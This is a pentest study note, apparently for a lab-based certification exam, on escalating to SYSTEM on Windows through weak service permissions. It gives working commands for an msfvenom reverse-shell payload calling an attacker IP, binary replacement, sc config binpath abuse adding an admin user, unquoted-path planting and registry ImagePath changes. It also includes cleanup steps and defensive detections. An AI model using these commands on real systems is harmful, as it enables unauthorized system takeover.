# 🔓 08_Weak_Service_Permissions
> 🏛️ [[🏛️ HOME]]  ·  [[🗂️ WINPE_HUB]]

> [!TLDR]
> **WHEN:** You have access to a system with third-party software or custom services that have misconfigured Access Control Lists (ACLs).
>
> **FLOW:** ENUMERATE SERVICES → CHECK PERMISSIONS (`icacls`/`accesschk`) → MODIFY BINARY/PATH/REGISTRY → TRIGGER EXECUTION
>
> **PRIMARY CHECKS:** `SharpUp`, `accesschk.exe`, `icacls`, `sc config`, `wmic service`
>
> **GOAL:** Escalate to `SYSTEM` or `Administrator` by exploiting writable service binaries, weak service permissions, unquoted paths, or modifiable registry keys.

---

## 🎯 OBJECTIVE

Identify and exploit misconfigured permissions on Windows services, files, or registry keys. Since services often run as `NT AUTHORITY\SYSTEM`, gaining write access to their configuration or executable provides a direct path to complete system compromise.

---

# 🔎 01 — DISCOVERY

## Automated

```powershell
# SharpUp (Part of GhostPack) - Automatically finds weak permissions
.\SharpUp.exe audit

# WinPEAS (Will flag writable service binaries/paths)
.\winPEAS.exe quiet cmd
```

## Manual

### Service & Path Enumeration

```cmd
# Find auto-starting services with unquoted paths or outside C:\Windows
wmic service get name,displayname,pathname,startmode | findstr /i "auto" | findstr /i /v "c:\windows\\" | findstr /i /v """"

# Check specific service permissions (Requires accesschk.exe from Sysinternals)
accesschk.exe /accepteula -quvcw <ServiceName>
# Look for: SERVICE_ALL_ACCESS or SERVICE_CHANGE_CONFIG for BUILTIN\Users or Everyone

# Check file system permissions on the service binary
icacls "C:\Program Files (x86)\VulnerableApp\Service.exe"
# Look for: (F) Full Control or (M) Modify for BUILTIN\Users or Everyone
```

> [!CHECK]  
> **Look for:**
> - `SERVICE_ALL_ACCESS` or `SERVICE_CHANGE_CONFIG` for low-privileged users.
> - `(F)` or `(M)` permissions on the service executable or its parent directory.
> - `ImagePath` registry keys with weak ACLs.

---

# 🧭 02 — DECISION TREE

```text
                     SERVICE/FILE FOUND
                          │
                          ▼
                 Check Permissions
                    │
        ┌───────────┼───────────┬───────────┐
        ▼           ▼           ▼           ▼
    File (F/M)   Service Config  Unquoted Path  Registry (ImagePath)
        │           │               │               │
        ▼           ▼               ▼               ▼
  Replace Binary  sc config      Plant EXE in    Modify ImagePath
  with Payload    binpath        path hierarchy  to Payload
        │           │               │               │
        ▼           ▼               ▼               ▼
  Restart Service Restart Service  Restart Service Restart Service
        │           │               │               │
        └───────────┴───────┬───────┴───────────────┘
                            ▼
                    Verify SYSTEM / Admin
```

---

# 💥 03 — EXPLOITATION

## Attack Vector 1 — Permissive File System ACLs (Binary Replacement)

> [!WHEN]  
> You have Full Control or Modify permissions on the service executable itself.

### EXPLOIT

```cmd
# 1. Backup original binary (optional but good practice)
copy "C:\Program Files\VulnerableApp\Service.exe" C:\temp\Service.exe.bak

# 2. Generate malicious payload (on attack machine)
msfvenom -p windows/x64/shell_reverse_tcp LHOST=172.16.5.200 LPORT=4444 -f exe > malicious.exe

# 3. Transfer and replace the binary on target
copy /Y malicious.exe "C:\Program Files\VulnerableApp\Service.exe"

# 4. Restart the service to trigger execution
sc stop VulnerableService
sc start VulnerableService
```

---

## Attack Vector 2 — Weak Service Permissions (`sc config`)

> [!WHEN]  
> You have `SERVICE_CHANGE_CONFIG` rights, but cannot modify the binary file itself.

### EXPLOIT

```cmd
# 1. Modify the service binary path to execute a command
sc config VulnerableService binpath= "cmd.exe /c net localgroup administrators htb-student /add"

# 2. Restart the service to execute the command
sc stop VulnerableService
sc start VulnerableService

# 3. Verify privilege escalation
net localgroup administrators
```

> [!WARNING]  
> If the service is currently running, you must stop it first. If it fails to stop, you may need to reboot the machine (if permitted).

---

## Attack Vector 3 — Unquoted Service Paths

> [!WHEN]  
> A service path contains spaces and is not enclosed in quotes (e.g., `C:\Program Files\My App\service.exe`).

### EXPLOIT

Windows attempts to execute the path by breaking it at spaces:
1. `C:\Program.exe`
2. `C:\Program Files\My.exe`
3. `C:\Program Files\My App\service.exe`

```cmd
# Check if you can write to any of the higher-level directories
icacls "C:\Program Files"
icacls "C:\Program Files\My App"

# If writable, place your payload named appropriately
copy malicious.exe "C:\Program Files\My.exe"

# Restart the service
sc stop "My App Service"
sc start "My App Service"
```

> [!CHECK]  
> Modern Windows restricts writing to `C:\Program Files` for standard users, but custom installation directories (e.g., `C:\CustomApp\`) are frequently misconfigured.

---

## Attack Vector 4 — Permissive Registry ACLs

> [!WHEN]  
> You have write access to the service's registry key (`HKLM\SYSTEM\CurrentControlSet\Services\<ServiceName>`).

### EXPLOIT

```powershell
# 1. Modify the ImagePath registry value
Set-ItemProperty -Path "HKLM:\SYSTEM\CurrentControlSet\Services\VulnerableService" -Name "ImagePath" -Value "C:\temp\malicious.exe"

# 2. Restart the service
sc stop VulnerableService
sc start VulnerableService
```

---

# 🧪 04 — VERIFICATION

After exploitation:

```cmd
# Verify group membership
net localgroup administrators

# Verify integrity level
whoami /groups | findstr "Mandatory Label"

# Check for reverse shell connection on attack machine
```

> [!SUCCESS]  
> You have successfully added your user to the Administrators group or received a SYSTEM reverse shell.

---

# 🧹 05 — CLEANUP

> [!WARNING]  
> Restoring the original state is critical to avoid breaking the service and triggering alerts.

### Action

```cmd
# If you used sc config, restore the original path
sc config VulnerableService binpath= "C:\Program Files\VulnerableApp\Service.exe"

# If you replaced the binary, restore the backup
copy /Y C:\temp\Service.exe.bak "C:\Program Files\VulnerableApp\Service.exe"

# Remove added user (if applicable)
net localgroup administrators htb-student /delete

# Restart service to normal state
sc start VulnerableService
```

---

# 🗺️ 06 — EXAM MENTAL MODEL

```text
WEAK PERMISSIONS
│
├── Enumerate (SharpUp / accesschk / icacls)
├── Vector A: Writable Binary → Replace & Restart
├── Vector B: Service Change Config → sc config binpath & Restart
├── Vector C: Unquoted Path → Plant EXE in path hierarchy
└── Vector D: Registry ImagePath → Modify & Restart
```

---

# ⚡ 07 — QUICK REFERENCE

|Goal|Command|
|---|---|
|Find Weak Services|`.\SharpUp.exe audit`|
|Check Service Perms|`accesschk.exe -quvcw <ServiceName>`|
|Check File Perms|`icacls "C:\path\to\file.exe"`|
|Find Unquoted Paths|`wmic service get name,pathname \| findstr /i /v "c:\windows\\" \| findstr /i /v """"`|
|Modify Service Path|`sc config <Service> binpath= "cmd /c <command>"`|
|Modify Registry Path|`Set-ItemProperty -Path HKLM:\...\Services\<Svc> -Name ImagePath -Value "<path>"`|
|Restart Service|`sc stop <Service>` → `sc start <Service>`|

---

# 🛡️ 08 — DEFENSIVE NOTES

|Attack Vector|Detection|Mitigation|
|---|---|---|
|Binary Replacement|File Integrity Monitoring (FIM) alerts|Restrict write access to Program Files; AppLocker|
|Service Config Change|Event ID 7040 (Service start type changed)|Least privilege for service accounts; Monitor `sc.exe`|
|Unquoted Path|Process creation from unusual paths|Always quote service paths in registry/installers|
|Registry Modification|Event ID 4657 (Registry value modified)|Audit `HKLM\SYSTEM\CurrentControlSet\Services`|

---

# 🧠 09 — MUST REMEMBER

> [!ABSTRACT]  
> **Permissions are the gatekeepers of Windows.** A single misconfigured `(F)` or `SERVICE_CHANGE_CONFIG` right on a SYSTEM service is a guaranteed escalation path. Always check both the file and the service configuration.

> [!TLDR]  
> **1. Enumerate (SharpUp/accesschk) → 2. Identify Weakness (File/Service/Registry) → 3. Modify Payload/Path → 4. Restart Service → 5. Cleanup.**

---

---
> [!INFO] 🗂️ Navigation
> Section hub → [[🗂️ WINPE_HUB]]  ·  Manual home → [[README]]

